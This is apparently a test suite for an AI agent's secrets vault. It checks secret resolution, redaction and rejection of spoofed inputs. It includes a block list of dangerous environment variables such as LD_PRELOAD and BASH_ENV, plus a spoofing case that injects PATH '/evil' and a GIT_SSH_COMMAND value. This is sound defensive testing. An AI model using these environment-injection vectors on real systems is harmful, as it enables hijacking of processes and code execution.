import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import {
  createStore,
  normalizeVaultItem,
  stripVaultItemSecret,
} from "../src/store/index.js";
import { createServer } from "../src/server/index.js";
import {
  clearEphemeralSecrets,
  createSecretPairReplacer,
  findUnresolvedSecretHandles,
  registerEphemeralSecret,
  resolveSecretHandle,
  resolveShellSecrets,
  scrubSecretValuesDeep,
  validateEnvVarName,
} from "../src/agent/secret-resolver.js";
import { runTool } from "../src/agent/tools.js";
import { buildHostEnvForSpawn, runHostTool } from "../src/agent/host-tools.js";
import { createHostBridge } from "../src/lib/host-bridge.js";
import {
  BOT_COLLAB_TOOL_DECLARATIONS,
  redactToolArgsForDisplay,
  runBotCollabTool,
} from "../src/agent/bot-tools.js";
import { createControl, runTask } from "../src/agent/loop.js";
import { runSubtask } from "../src/agent/subtask-runner.js";
import {
  buildSystemInstruction,
  formatBoundedVaultLines,
  MAX_PROMPT_VAULT_ITEMS,
  PROMPT_BUDGET_SOFT_LIMIT_CHARS,
} from "../src/agent/prompt.js";
import { preflightValidatePromptDir } from "../src/agent/prompt-registry.js";
import { readKnowledgeTopic, searchKnowledge } from "../src/agent/knowledge-loader.js";
import { validateToolCallSecretHandles } from "../src/agent/secret-resolver.js";

test("normalizeVaultItem & stripVaultItemSecret migrate legacy items and omit all secret fields", () => {
  const legacy = {
    id: "v-mig-1",
    category: "credential",
    title: "LegacyBank",
    subtitle: "u@test.com",
    password: "LegacyPlainPassword#99",
  };
  const norm = normalizeVaultItem(legacy);
  assert.ok(norm);
  assert.equal(norm.kind, "login");
  assert.equal(norm.status, "active");
  assert.equal(norm.secretValue, "LegacyPlainPassword#99");
  assert.equal(norm.password, "LegacyPlainPassword#99");
  assert.equal("passwordEnc" in (norm as any), false);

  const pub = stripVaultItemSecret(norm);
  assert.equal(pub.hasPassword, true);
  assert.equal(pub.hasSecret, true);
  assert.equal(pub.secretMask, "••••d#99");
  assert.equal("password" in pub, false);
  assert.equal("secretValue" in pub, false);
  assert.equal("extraFields" in pub, false);

  const shortSecret = normalizeVaultItem({
    id: "sec_short",
    kind: "token",
    status: "staging",
    title: "Short",
    secretValue: "abc12",
  });
  assert.ok(shortSecret);
  assert.equal(shortSecret.status, "staging");
  assert.equal(stripVaultItemSecret(shortSecret).secretMask, "••••");

  const extraOnly = normalizeVaultItem({
    id: "sec_extra",
    kind: "api_key",
    title: "AppCreds",
    extraFields: { app_id: "cli_123", app_secret: "sec_xyz_999" },
  });
  assert.ok(extraOnly);
  const extraPub = stripVaultItemSecret(extraOnly);
  assert.equal(extraPub.hasPassword, false);
  assert.equal(extraPub.hasSecret, true);
  assert.equal(extraPub.secretMask, undefined);
  assert.deepEqual(extraPub.extraFieldKeys, ["app_id", "app_secret"]);
  assert.equal("extraFields" in extraPub, false);
});

test("Vault HTTP staging/promote/clear/reveal routes emit vault_updated and enforce route precedence", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-vault-m3-http-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));

  const store = createStore(dir);
  const srv = createServer({
    store,
    config: { port: 0, host: "127.0.0.1", dataDir: dir },
  });
  await new Promise<void>((resolve) => srv.listen(0, "127.0.0.1", () => resolve()));
  t.after(async () => {
    srv.closeAllConnections?.();
    await new Promise<void>((resolve) => srv.close(() => resolve()));
  });
  const port = (srv.address() as any).port;
  const base = `http://127.0.0.1:${port}`;

  const wsEvents: any[] = [];
  const ws = new WebSocket(`ws://127.0.0.1:${port}/ws`);
  await new Promise((resolve, reject) => {
    ws.addEventListener("open", resolve, { once: true });
    ws.addEventListener("error", reject, { once: true });
  });
  t.after(() => ws.close());
  ws.addEventListener("message", (evt) => {
    try {
      wsEvents.push(JSON.parse(String(evt.data)));
    } catch {}
  });

  // 1. Reject empty secret on /api/vault/stage
  const badEmpty = await fetch(`${base}/api/vault/stage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ title: "NoSecret" }),
  });
  assert.equal(badEmpty.status, 400);

  // 2. Reject dangerous envVarName on /api/vault/stage
  const badEnv = await fetch(`${base}/api/vault/stage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      secretValue: "sk-test-12345678",
      envVarName: "LD_PRELOAD",
    }),
  });
  assert.equal(badEnv.status, 400);

  // 3. Stage two secrets
  const stage1Res = await fetch(`${base}/api/vault/stage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      kind: "api_key",
      title: "OpenAI Key",
      secretValue: "sk-proj-secret-abcdef1234",
      extraFields: { org_id: "org_test_99" },
    }),
  });
  assert.equal(stage1Res.status, 201);
  const stage1: any = await stage1Res.json();
  assert.match(stage1.id, /^sec_[a-f0-9]+$/);
  assert.equal(stage1.token, `{{vault:${stage1.id}}}`);
  assert.equal(stage1.envVarName, "OPENAI_KEY");
  assert.equal(stage1.envVar, "OPENAI_KEY");
  assert.equal(stage1.item.status, "staging");
  assert.equal(stage1.item.secretMask, "••••1234");
  assert.equal("secretValue" in stage1.item, false);

  const stage2Res = await fetch(`${base}/api/vault/stage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      secretValue: "ghp_stage_two_99887766",
    }),
  });
  assert.equal(stage2Res.status, 201);
  const stage2: any = await stage2Res.json();
  assert.match(stage2.item.title, /^临时密钥 #/);

  // 4. Filter ?status=staging / ?status=active
  const stagingList: any = await (await fetch(`${base}/api/vault?status=staging`)).json();
  assert.equal(stagingList.items.length, 2);
  const activeBefore: any = await (await fetch(`${base}/api/vault?status=active`)).json();
  assert.equal(activeBefore.items.length, 0);

  // 5. Promote stage1 -> active
  const promoteRes = await fetch(`${base}/api/vault/${stage1.id}/promote`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      title: "OpenAI Production",
      envVarName: "OPENAI_API_KEY",
      notes: "Promoted from staging",
    }),
  });
  assert.equal(promoteRes.status, 200);
  const promoted: any = await promoteRes.json();
  assert.equal(promoted.item.status, "active");
  assert.equal(promoted.item.title, "OpenAI Production");
  assert.equal(promoted.item.envVarName, "OPENAI_API_KEY");

  // 6. Reveal includes secretValue + password + extraFields
  const reveal: any = await (
    await fetch(`${base}/api/vault/${stage1.id}/reveal`, { method: "POST" })
  ).json();
  assert.equal(reveal.hasPassword, true);
  assert.equal(reveal.hasSecret, true);
  assert.equal(reveal.password, "sk-proj-secret-abcdef1234");
  assert.equal(reveal.secretValue, "sk-proj-secret-abcdef1234");
  assert.deepEqual(reveal.extraFields, { org_id: "org_test_99" });

  // 7. DELETE /api/vault/staging removes only remaining staging item (not promoted active item)
  const clearRes = await fetch(`${base}/api/vault/staging`, { method: "DELETE" });
  assert.equal(clearRes.status, 200);
  const clearJson: any = await clearRes.json();
  assert.equal(clearJson.ok, true);
  assert.equal(clearJson.removedCount, 1);

  const afterClear: any = await (await fetch(`${base}/api/vault`)).json();
  assert.equal(afterClear.items.length, 1);
  assert.equal(afterClear.items[0].id, stage1.id);
  assert.equal(afterClear.items[0].status, "active");

  await new Promise((r) => setTimeout(r, 30));
  const vaultUpdatedCount = wsEvents.filter((e) => e.type === "vault_updated").length;
  assert.ok(vaultUpdatedCount >= 4, `Expected >=4 vault_updated WS events, got ${vaultUpdatedCount}`);
});

test("secret-resolver enforces env whitelist/blocklist, resolves handles, rewrites shell quotes, and scrubs multi-encodings", () => {
  clearEphemeralSecrets();
  assert.equal(validateEnvVarName("OPENAI_API_KEY").ok, true);
  assert.equal(validateEnvVarName("_CUSTOM_TOKEN_2").ok, true);
  for (const bad of [
    "lowercase",
    "1STARTS_WITH_DIGIT",
    "HAS-DASH",
    "HAS SPACE",
    "PATH",
    "LD_PRELOAD",
    "LD_AUDIT",
    "DYLD_INSERT_LIBRARIES",
    "DYLD_FRAMEWORK_PATH",
    "NODE_OPTIONS",
    "PYTHONPATH",
    "PYTHONHOME",
    "HOME",
    "SHELL",
    "IFS",
    "ENV",
    "BASH_ENV",
    "BASH_FUNC_evil",
    "WSLENV",
  ]) {
    assert.equal(validateEnvVarName(bad).ok, false, `Expected ${bad} to be rejected`);
  }

  const vaultItems = [
    {
      id: "sec_api1",
      kind: "api_key",
      status: "staging",
      title: "API",
      envVarName: "MY_API_KEY",
      secretValue: "sk-alpha+beta/gamma=delta!",
      extraFields: { secondary: "sub-secret-value-99" },
    },
    {
      id: "sec_ssh1",
      kind: "ssh_key",
      status: "active",
      title: "Deploy SSH",
      secretValue: "-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----",
    },
  ];

  // Resolve primary & subfield
  const rMain = resolveSecretHandle("{{vault:sec_api1}}", { vaultItems });
  assert.equal(rMain.ok, true);
  if (rMain.ok) assert.equal(rMain.value, "sk-alpha+beta/gamma=delta!");

  const rSub = resolveSecretHandle("{{vault:sec_api1.secondary}}", { vaultItems });
  assert.equal(rSub.ok, true);
  if (rSub.ok) assert.equal(rSub.value, "sub-secret-value-99");

  // POSIX quote-aware rewriting
  const posix = resolveShellSecrets({
    command: `curl -H 'Bearer {{vault:sec_api1}}' -H "X-Sub: {{vault:sec_api1.secondary}}" {{vault:sec_api1}}`,
    vaultItems,
    syntax: "posix",
  });
  assert.equal(posix.ok, true);
  assert.ok(!posix.command.includes("sk-alpha+beta"));
  assert.ok(!posix.command.includes("sub-secret-value-99"));
  assert.equal(
    posix.command,
    `curl -H 'Bearer '"$MY_API_KEY"'' -H "X-Sub: $TWINKLE_SECRET_1" "$MY_API_KEY"`
  );
  assert.equal(posix.extraEnv.MY_API_KEY, "sk-alpha+beta/gamma=delta!");
  assert.equal(posix.extraEnv.TWINKLE_SECRET_1, "sub-secret-value-99");

  // PowerShell quote-aware rewriting (including single-quoted span)
  const ps = resolveShellSecrets({
    command: `Invoke-RestMethod -Headers @{ Authorization = 'Bearer {{vault:sec_api1}}' } -Uri https://example.com/{{vault:sec_api1.secondary}}`,
    vaultItems,
    syntax: "powershell",
  });
  assert.equal(ps.ok, true);
  assert.ok(!ps.command.includes("sk-alpha+beta"));
  assert.match(ps.command, /"Bearer \$env:MY_API_KEY"/);
  assert.match(ps.command, /\$env:TWINKLE_SECRET_1/);

  // ssh_key routes to extraFiles by default
  const sshRes = resolveShellSecrets({
    command: `ssh -i {{vault:sec_ssh1}} user@host`,
    vaultItems,
    syntax: "posix",
  });
  assert.equal(sshRes.ok, true);
  assert.equal(sshRes.extraFiles.length, 1);
  assert.equal(sshRes.extraFiles[0].envVar, "TWINKLE_SECRET_1");
  assert.equal(Object.keys(sshRes.extraEnv).length, 0);

  // Ephemeral secret in secret_refs allowed; inline in command refused
  const ephemRef = registerEphemeralSecret("EphemSecret#456");
  const ephemRefRes = resolveShellSecrets({
    command: `echo "$MY_OTP"`,
    secretRefs: [{ ref: ephemRef, env: "MY_OTP" }],
    vaultItems,
  });
  assert.equal(ephemRefRes.ok, true);
  assert.equal(ephemRefRes.extraEnv.MY_OTP, "EphemSecret#456");

  const inlineEphem = resolveShellSecrets({
    command: `echo ${ephemRef}`,
    vaultItems,
  });
  assert.equal(inlineEphem.ok, false);
  assert.match(inlineEphem.error || "", /Refusing to inject credential secret_ref/);

  // Multi-encoding scrub (plaintext, Base64, Base64URL, URL-encoded, JSON-escaped) + image blob preservation
  const secret = 'my "secret" key+1/2=3';
  const b64 = Buffer.from(secret, "utf8").toString("base64");
  const b64NoPad = b64.replace(/=+$/, "");
  const b64url = Buffer.from(secret, "utf8").toString("base64url");
  const urlEnc = encodeURIComponent(secret);
  const urlPlus = urlEnc.replace(/%20/g, "+");
  const jsonEsc = JSON.stringify(secret).slice(1, -1);

  const imgData = "A".repeat(600);
  const scrubbed = scrubSecretValuesDeep(
    {
      plain: `val=${secret}`,
      b64,
      b64NoPad,
      b64url,
      urlEnc,
      urlPlus,
      jsonEsc,
      screenshot: { type: "image", data: imgData },
      png_base64: imgData,
      blob: { data: imgData },
    },
    [secret]
  );
  assert.equal(scrubbed.plain, "val=[REDACTED_SECRET]");
  assert.equal(scrubbed.b64, "[REDACTED_SECRET]");
  assert.equal(scrubbed.b64NoPad, "[REDACTED_SECRET]");
  assert.equal(scrubbed.b64url, "[REDACTED_SECRET]");
  assert.equal(scrubbed.urlEnc, "[REDACTED_SECRET]");
  assert.equal(scrubbed.urlPlus, "[REDACTED_SECRET]");
  assert.equal(scrubbed.jsonEsc, "[REDACTED_SECRET]");
  assert.equal(scrubbed.screenshot.data, imgData);
  assert.equal(scrubbed.png_base64, imgData);
  assert.equal(scrubbed.blob.data, imgData);
  assert.equal(scrubSecretValuesDeep({ png_base64: b64 }, [secret]).png_base64, "[REDACTED_SECRET]");

  assert.deepEqual(
    findUnresolvedSecretHandles({ a: "{{vault:sec_1}}", b: { type: "image", data: imgData } }),
    ["{{vault:sec_1}}"]
  );
  assert.deepEqual(
    findUnresolvedSecretHandles({ a: "{{vault:sec_1}}", b: { type: "image", data: "{{vault:skip}}" } }),
    ["{{vault:sec_1}}", "{{vault:skip}}"]
  );
});

test("runTool isolates vault secrets in run_shell/browser_type and scrubs catch errors", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-tools-m3-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  store.writeVault([
    {
      id: "sec_tok1",
      kind: "api_key",
      status: "staging",
      title: "Service Key",
      envVarName: "SERVICE_API_KEY",
      secretValue: "SuperSecretToken!2026",
    },
    {
      id: "sec_ssh2",
      kind: "ssh_key",
      status: "active",
      title: "SSH Key",
      secretValue: "PRIVATE-KEY-BODY-12345",
    },
  ]);

  const calls: any[] = [];
  const secretB64 = Buffer.from("SuperSecretToken!2026", "utf8").toString("base64");
  const client = {
    async health() {
      return { ok: true };
    },
    async call(route: string, body: any) {
      calls.push({ route, body });
      if (route === "/shell") {
        return {
          exit_code: 0,
          stdout: `raw=SuperSecretToken!2026 b64=${secretB64}`,
          stderr: encodeURIComponent("SuperSecretToken!2026"),
        };
      }
      return { ok: true };
    },
  };

  const callerArgs = {
    command: `curl -H "Authorization: Bearer {{vault:sec_tok1}}" https://api.example.com`,
    secret_refs: [{ ref: "{{vault:sec_ssh2}}", env: "SSH_KEY_FILE", as_file: true }],
  };
  const shellRes = await runTool("run_shell", callerArgs, client, {
    store,
    settleMs: 0,
  });

  assert.equal(calls.length, 1);
  assert.equal(calls[0].route, "/shell");
  assert.equal("secret_refs" in calls[0].body, false);
  assert.ok(!calls[0].body.command.includes("SuperSecretToken!2026"));
  assert.equal(calls[0].body.extra_env.SERVICE_API_KEY, "SuperSecretToken!2026");
  assert.equal(calls[0].body.extra_files.length, 1);
  assert.equal(calls[0].body.extra_files[0].env_var, "SSH_KEY_FILE");
  assert.equal(calls[0].body.extra_files[0].content, "PRIVATE-KEY-BODY-12345");
  assert.equal(shellRes.result.stdout, "raw=[REDACTED_SECRET] b64=[REDACTED_SECRET]");
  assert.equal(shellRes.result.stderr, "[REDACTED_SECRET]");
  assert.match(callerArgs.command, /\{\{vault:sec_tok1\}\}/, "caller args must remain untouched");

  // Reject vault handle in non-shell/non-type tool
  const prevLen = calls.length;
  const blockedRead = await runTool(
    "read_file",
    { path: "/tmp/{{vault:sec_tok1}}" },
    client,
    { store, settleMs: 0 }
  );
  assert.match(blockedRead.result.error || "", /Refusing to inject vault secret/);
  assert.equal(calls.length, prevLen);

  // browser_type supports {{vault:...}}, marks sensitive=true, and scrubs catch errors
  const failingClient = {
    async health() {
      return { ok: true };
    },
    async call(route: string, body: any) {
      calls.push({ route, body });
      const err: any = new Error(
        `failed typing ${body.text} (b64=${Buffer.from(body.text).toString("base64")})`
      );
      err.details = { tabs: [{ title: `tab ${body.text}` }] };
      throw err;
    },
  };
  const errRes = await runTool(
    "browser_type",
    { ref: "e1", text: "{{vault:sec_tok1}}" },
    failingClient,
    { store, settleMs: 0 }
  );
  assert.ok(!JSON.stringify(errRes).includes("SuperSecretToken!2026"));
  assert.ok(!JSON.stringify(errRes).includes(secretB64));
  assert.match(errRes.result.error, /\[REDACTED_SECRET\]/);
  assert.match(errRes.result.tabs[0].title, /\[REDACTED_SECRET\]/);
});

test("runHostTool injects env & 0600 temp files, cleans up in finally on success & abort, and scrubs outputs", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-host-m3-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sshBody = "-----BEGIN KEY-----\nSecretKeyMaterial987654\n-----END KEY-----";
  store.writeVault([
    {
      id: "sec_host_env",
      kind: "api_key",
      status: "active",
      title: "Host API",
      envVarName: "HOST_API_KEY",
      secretValue: "HostSecret#998877",
    },
    {
      id: "sec_host_ssh",
      kind: "ssh_key",
      status: "active",
      title: "Host SSH",
      envVarName: "HOST_SSH_KEY_FILE",
      secretValue: sshBody,
    },
  ]);

  const out = await runHostTool(
    "host_run_shell",
    {
      command: `"${process.execPath}" -e "const fs = require('fs'); const p = process.env.HOST_SSH_KEY_FILE; const st = fs.statSync(p); const content = fs.readFileSync(p, 'utf8'); process.stdout.write(JSON.stringify({ env: process.env.HOST_API_KEY, filePath: p, mode: (st.mode & 0o777).toString(8), match: content === '-----BEGIN KEY-----\\nSecretKeyMaterial987654\\n-----END KEY-----', b64: Buffer.from(process.env.HOST_API_KEY).toString('base64') }));"`,
      secret_refs: [
        { ref: "{{vault:sec_host_env}}" },
        { ref: "{{vault:sec_host_ssh}}" },
      ],
    },
    { store }
  );
  assert.equal(out.result.exitCode, 0);
  const parsed = JSON.parse(out.result.stdout);
  assert.equal(parsed.env, "[REDACTED_SECRET]");
  assert.equal(parsed.b64, "[REDACTED_SECRET]");
  assert.equal(parsed.match, true);
  if (process.platform !== "win32") {
    assert.equal(parsed.mode, "600");
  }
  assert.equal(fs.existsSync(parsed.filePath), false, "temp secret file must be deleted");
  assert.equal(fs.existsSync(path.dirname(parsed.filePath)), false, "temp secret dir must be deleted");

  // Verify cleanup on abort AND scrubbed error message
  const beforeTmpDirs = new Set(
    fs.readdirSync(os.tmpdir()).filter((n) => n.startsWith("twinklebot-secret-"))
  );
  const ac = new AbortController();
  const abortPromise = runHostTool(
    "host_run_shell",
    {
      command: `"${process.execPath}" -e "setTimeout(() => {}, 10000)"`,
      secret_refs: [
        { ref: "{{vault:sec_host_env}}" },
        { ref: "{{vault:sec_host_ssh}}" },
      ],
    },
    { store, signal: ac.signal }
  );
  setTimeout(
    () =>
      ac.abort(
        new Error(`aborted with HostSecret#998877 and ${sshBody}`)
      ),
    50
  );
  await assert.rejects(
    () => abortPromise,
    (err: any) => {
      assert.ok(!err.message.includes("HostSecret#998877"));
      assert.ok(!err.message.includes("SecretKeyMaterial987654"));
      assert.match(err.message, /\[REDACTED_SECRET\]/);
      assert.match(err.message, /aborted/i);
      return true;
    }
  );
  const afterTmpDirs = fs
    .readdirSync(os.tmpdir())
    .filter((n) => n.startsWith("twinklebot-secret-") && !beforeTmpDirs.has(n));
  assert.deepEqual(afterTmpDirs, [], "no leaked twinklebot-secret-* temp dirs after abort");

  // Reject unresolved handle on non-shell host tool
  const badHostRead = await runHostTool("host_read_file", {
    path: "/tmp/{{vault:sec_host_env}}",
  });
  assert.equal(badHostRead.result.ok, false);
  assert.match(badHostRead.result.error, /Refusing to pass unresolved secret handles/);

  // Windows WSL WSLENV helper check
  const wslEnv = buildHostEnvForSpawn({
    platform: "win32",
    shell: "wsl",
    baseEnv: { WSLENV: "EXISTING_VAR" },
    extraEnv: { HOST_API_KEY: "v1" },
    filePathsByEnvVar: { HOST_SSH_KEY_FILE: "C:\\tmp\\id_secret" },
  });
  assert.equal(wslEnv.WSLENV, "EXISTING_VAR:HOST_API_KEY:HOST_SSH_KEY_FILE/p");
});

test("hostBridge Cloud<->Host RPC resolves secrets server-side, formats PowerShell for win32, and scrubs RPC results & errors", async (t) => {
  const cloudDir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-bridge-sec-cloud-"));
  const localDir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-bridge-sec-local-"));
  t.after(() => {
    fs.rmSync(cloudDir, { recursive: true, force: true });
    fs.rmSync(localDir, { recursive: true, force: true });
  });

  const cloudStore = createStore(cloudDir);
  cloudStore.writeVault([
    {
      id: "sec_cloud_1",
      kind: "api_key",
      status: "staging",
      title: "Cloud Secret",
      envVarName: "CLOUD_API_TOKEN",
      secretValue: "CloudRpcSecret!2026",
    },
  ]);

  const localStore = createStore(localDir);
  const localServer = createServer({
    store: localStore,
    executor: { health: async () => ({ ok: true }) },
    config: {
      deployEnv: "local",
      initialRole: "host_executor",
      port: 0,
      localControlToken: "local-ctrl-tok",
      writeRoots: [localDir],
    },
  });
  await new Promise<void>((r) => localServer.listen(0, "127.0.0.1", r));
  t.after(async () => {
    localServer.closeAllConnections?.();
    await new Promise<void>((r) => localServer.close(() => r()));
  });
  const localUrl = `http://127.0.0.1:${(localServer.address() as any).port}`;

  const sentPayloads: any[] = [];
  const fakeWsServer = {
    getClients: () => [{ id: "mac_client" }, { id: "win_client" }],
    sendToClient: (clientId: string, payload: any) => {
      sentPayloads.push({ clientId, payload });
      return true;
    },
  };

  const bridge = createHostBridge({ wsServer: fakeWsServer, store: cloudStore });
  bridge.registerHostMeta("mac_client", {
    hostId: "mac-1",
    hostname: "Mac",
    platform: "darwin",
  });
  bridge.registerHostMeta("win_client", {
    hostId: "win-1",
    hostname: "WinPC",
    platform: "win32",
  });

  // 1. End-to-end Cloud->Local execution via POST /api/host/execute
  const execPromise = bridge.execute({
    name: "host_run_shell",
    clientId: "mac_client",
    args: {
      command: `"${process.execPath}" -e "process.stdout.write('val={{vault:sec_cloud_1}}')"`,
    },
  });
  assert.equal(sentPayloads.length, 1);
  const reqPayload = sentPayloads[0].payload;
  assert.equal("secret_refs" in reqPayload.args, false);
  assert.ok(!reqPayload.args.command.includes("CloudRpcSecret!2026"));
  assert.equal(reqPayload.args.extraEnv.CLOUD_API_TOKEN, "CloudRpcSecret!2026");

  const localHttpRes = await fetch(`${localUrl}/api/host/execute`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "X-Local-Control-Token": "local-ctrl-tok",
    },
    body: JSON.stringify({
      tool: reqPayload.tool,
      args: reqPayload.args,
      approved: true,
    }),
  });
  const localJson: any = await localHttpRes.json();
  assert.equal(localJson.ok, true);
  assert.equal(localJson.result.stdout, "val=[REDACTED_SECRET]");

  bridge.resolveRpc(reqPayload.rpcId, {
    ok: true,
    result: localJson.result,
  });
  const finalRpc: any = await execPromise;
  assert.equal(finalRpc.result.stdout, "val=[REDACTED_SECRET]");

  // 2. Rejected RPC error must also be scrubbed
  const errPromise = bridge.execute({
    name: "host_run_shell",
    clientId: "mac_client",
    args: {
      command: "echo ok",
      secret_refs: [{ ref: "{{vault:sec_cloud_1}}" }],
    },
  });
  const errRpcId = sentPayloads[1].payload.rpcId;
  bridge.resolveRpc(errRpcId, {
    ok: false,
    error: `RPC failed with ${Buffer.from("CloudRpcSecret!2026").toString("base64")}`,
  });
  await assert.rejects(
    () => errPromise,
    (err: any) => {
      assert.equal(err.message, "RPC failed with [REDACTED_SECRET]");
      return true;
    }
  );

  // 3. Windows platform rewrites inline {{vault:...}} using PowerShell $env:VAR
  const winPromise = bridge.execute({
    name: "host_run_shell",
    clientId: "win_client",
    args: {
      command: `Invoke-RestMethod -Headers @{ Authorization = 'Bearer {{vault:sec_cloud_1}}' }`,
    },
  });
  const winReq = sentPayloads[2].payload;
  assert.match(winReq.args.command, /"Bearer \$env:CLOUD_API_TOKEN"/);
  assert.equal(winReq.args.extraEnv.CLOUD_API_TOKEN, "CloudRpcSecret!2026");
  bridge.resolveRpc(winReq.rpcId, { ok: true, result: { ok: true } });
  await winPromise;

  // 4. Reject unresolved handle on non-shell host tool before WS send
  const prevCount = sentPayloads.length;
  await assert.rejects(
    () =>
      bridge.execute({
        name: "host_read_file",
        clientId: "mac_client",
        args: { path: "/tmp/{{vault:sec_cloud_1}}" },
      }),
    /Refusing to send unresolved secret handles/
  );
  assert.equal(sentPayloads.length, prevCount);
});

test("redactSecretInSessionFiles atomically redacts history, ndjson, eventsCache, and session metadata while preserving images", () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-redact-sess-"));
  try {
    const store = createStore(dir);
    const rawSecret = 'sk-test-"quote"\nline2';
    const jsonEscaped = JSON.stringify(rawSecret).slice(1, -1);
    const session = store.createSession({
      title: "Secret Capture Bot",
      subtitle: `Using key ${rawSecret}`,
    });
    store.updateSession(session.id, {
      lastMessagePreview: `Last: ${rawSecret}`,
      touch: false,
    });
    const beforeUpdatedAt = store.getSession(session.id)!.updatedAt;

    // Write history with raw secret in user_input and JSON-escaped secret in function_result
    store.saveHistory(session.id, [
      { type: "user_input", content: [{ type: "text", text: `Use ${rawSecret} please` }] },
      { type: "function_call", id: "c1", name: "vault_manage", args: { secret_value: rawSecret } },
      {
        type: "function_result",
        id: "c1",
        name: "vault_manage",
        result: JSON.stringify({ captured: rawSecret, ok: true }),
      },
    ]);

    // Write ndjson events (populated in eventsCache) including an image blob
    const largeImageData = "B".repeat(700);
    store.appendEvent(session.id, { type: "user", text: `Use ${rawSecret} please` });
    store.appendEvent(session.id, {
      type: "tool_call",
      name: "vault_manage",
      args: { secret_value: rawSecret },
    });
    store.appendEvent(session.id, {
      type: "screenshot",
      image: { type: "image", data: largeImageData },
      data: largeImageData,
    });

    // Warm eventsCache via readEvents
    assert.equal(store.readEvents(session.id).length, 3);

    const replacement = "{{vault:sec_abcd1234}}";
    const res = store.redactSecretInSessionFiles(session.id, rawSecret, replacement);
    assert.equal(res.ok, true);
    assert.equal(res.updatedHistory, true);
    assert.equal(res.updatedEvents, true);
    assert.equal(res.changed, true);
    assert.equal(res.sessionChanged, true);
    assert.equal(res.events.length, 3);

    // Check history on disk
    const histRaw = fs.readFileSync(
      path.join(dir, "sessions", `${session.id}.history.json`),
      "utf-8"
    );
    assert.ok(!histRaw.includes(rawSecret));
    assert.ok(!histRaw.includes(jsonEscaped));
    const hist = store.loadHistory(session.id);
    assert.equal(hist[0].content[0].text, `Use ${replacement} please`);
    assert.equal(hist[1].args.secret_value, replacement);
    assert.equal(JSON.parse(hist[2].result).captured, replacement);

    // Check ndjson on disk AND eventsCache
    const ndjsonRaw = fs.readFileSync(
      path.join(dir, "sessions", `${session.id}.ndjson`),
      "utf-8"
    );
    assert.ok(!ndjsonRaw.includes(rawSecret));
    assert.ok(!ndjsonRaw.includes(jsonEscaped));
    const cachedEvents = store.readEvents(session.id);
    assert.equal(cachedEvents[0].text, `Use ${replacement} please`);
    assert.equal(cachedEvents[1].args.secret_value, replacement);
    assert.equal(cachedEvents[2].image.data, largeImageData);
    assert.equal(cachedEvents[2].data, largeImageData);

    // Check session metadata (touch: false preserves updatedAt)
    const afterSess = store.getSession(session.id)!;
    assert.equal(afterSess.subtitle, `Using key ${replacement}`);
    assert.equal(afterSess.lastMessagePreview, `Last: ${replacement}`);
    assert.equal(afterSess.updatedAt, beforeUpdatedAt);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

test("local-chrome-cdp suppresses sensitive input values in native-picker errors and snapshot names", () => {
  const src = fs.readFileSync(
    path.resolve("src/lib/local-chrome-cdp.ts"),
    "utf-8"
  );
  assert.match(
    src,
    /\(\!isSensitive \? \(el\.innerText \|\| el\.textContent \|\| el\.value\) : ''\)/
  );
  assert.match(
    src,
    /browser_type failed to set <input type="' \+ inputType \+ '"> value to ' \+ \(\$\{JSON\.stringify\(sensitive\)\} \? '"\[REDACTED_SECRET\]"' : JSON\.stringify\(val\)\)/
  );
});

test("M3 Iteration 2 regressions: spoofed extra_env/extraEnv, non-command handles, HTML/lowercase scrub, single-pass redaction, $(...) quoting, and vault envVarName type validation", async (t) => {
  // 1. runTool("run_shell") rejects caller-supplied extra_env / extra_files and non-command handles
  const shellCalls: any[] = [];
  const mockClient = {
    async health() {
      return { ok: true };
    },
    async call(route: string, body: any) {
      shellCalls.push({ route, body });
      return { exit_code: 0, stdout: "ok", stderr: "" };
    },
  };
  const spoofEnvRes = await runTool(
    "run_shell",
    {
      command: "echo hi",
      extra_env: { PATH: "/evil", GIT_SSH_COMMAND: "id", WSLENV: "FOO" },
    },
    mockClient,
    { settleMs: 0 }
  );
  assert.match(spoofEnvRes.result.error || "", /extra_env or extra_files are not allowed/i);
  assert.equal(shellCalls.length, 0);

  const spoofFilesRes = await runTool(
    "run_shell",
    {
      command: "echo hi",
      extra_files: [{ env_var: "MY_KEY", content: "secret" }],
    },
    mockClient,
    { settleMs: 0 }
  );
  assert.match(spoofFilesRes.result.error || "", /extra_env or extra_files are not allowed/i);
  assert.equal(shellCalls.length, 0);

  const nonCmdRunShell = await runTool(
    "run_shell",
    { command: "echo hi", cwd: "/tmp/{{vault:sec_tok1}}" },
    mockClient,
    { settleMs: 0 }
  );
  assert.match(nonCmdRunShell.result.error || "", /outside `command`/i);
  assert.equal(shellCalls.length, 0);

  const nonCmdHostShell = await runHostTool("host_run_shell", {
    command: "echo hi",
    cwd: "/tmp/{{vault:sec_tok1}}",
  });
  assert.equal(nonCmdHostShell.result.ok, false);
  assert.match(nonCmdHostShell.result.error || "", /outside `command`/i);

  // 2. hostBridge.execute rejects dangerous extraEnv and scrubs caller extraEnv on RPC return & error
  const sentPayloads: any[] = [];
  const fakeWsServer = {
    getClients: () => [{ id: "mac_client" }],
    sendToClient: (clientId: string, payload: any) => {
      sentPayloads.push({ clientId, payload });
      return true;
    },
  };
  const bridge = createHostBridge({ wsServer: fakeWsServer });
  bridge.registerHostMeta("mac_client", {
    hostId: "mac-1",
